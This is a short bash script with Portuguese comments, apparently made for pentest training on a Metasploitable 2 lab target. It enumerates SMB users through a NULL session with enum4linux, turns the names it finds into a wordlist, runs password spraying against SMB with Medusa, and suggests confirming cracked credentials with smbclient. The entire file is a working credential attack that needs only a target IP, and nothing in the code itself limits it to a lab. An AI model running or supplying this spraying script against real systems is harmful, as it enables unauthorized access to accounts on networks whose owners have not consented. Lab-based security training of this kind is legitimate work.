#!/usr/bin/env bash
#
# smb_spray.sh
# Enumeracao de usuarios via SMB (NULL session) + password spraying com Medusa,
# contra Metasploitable 2. Apenas em ambiente de laboratorio isolado.
#
# Uso: ./smb_spray.sh <IP_ALVO>

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Ex: ./smb_spray.sh 192.168.56.20}"
USERS_FILE="../wordlists/usuarios_smb.txt"
SPRAY_PASSWORDS="../wordlists/senhas_spray.txt"

echo "[*] Enumerando usuarios via SMB (enum4linux)..."
enum4linux -U "$TARGET" | tee "smb_enum_${TARGET}.txt"

echo "[*] Extraindo usuarios encontrados para wordlist..."
grep -oP '(?<=\[)[^\]]+(?=\])' "smb_enum_${TARGET}.txt" | sort -u > "$USERS_FILE" || true
echo "    Usuarios salvos em $USERS_FILE"

echo "[*] Iniciando password spraying (poucas senhas, muitos usuarios)..."
medusa -U "$USERS_FILE" \
       -P "$SPRAY_PASSWORDS" \
       -h "$TARGET" \
       -M smbnt \
       -t 2 \
       -f \
       -O "resultado_smb_spray_${TARGET}.txt"

echo "[*] Concluido. Valide manualmente com:"
echo "    smbclient -L //$TARGET -U 'usuario%senha'"
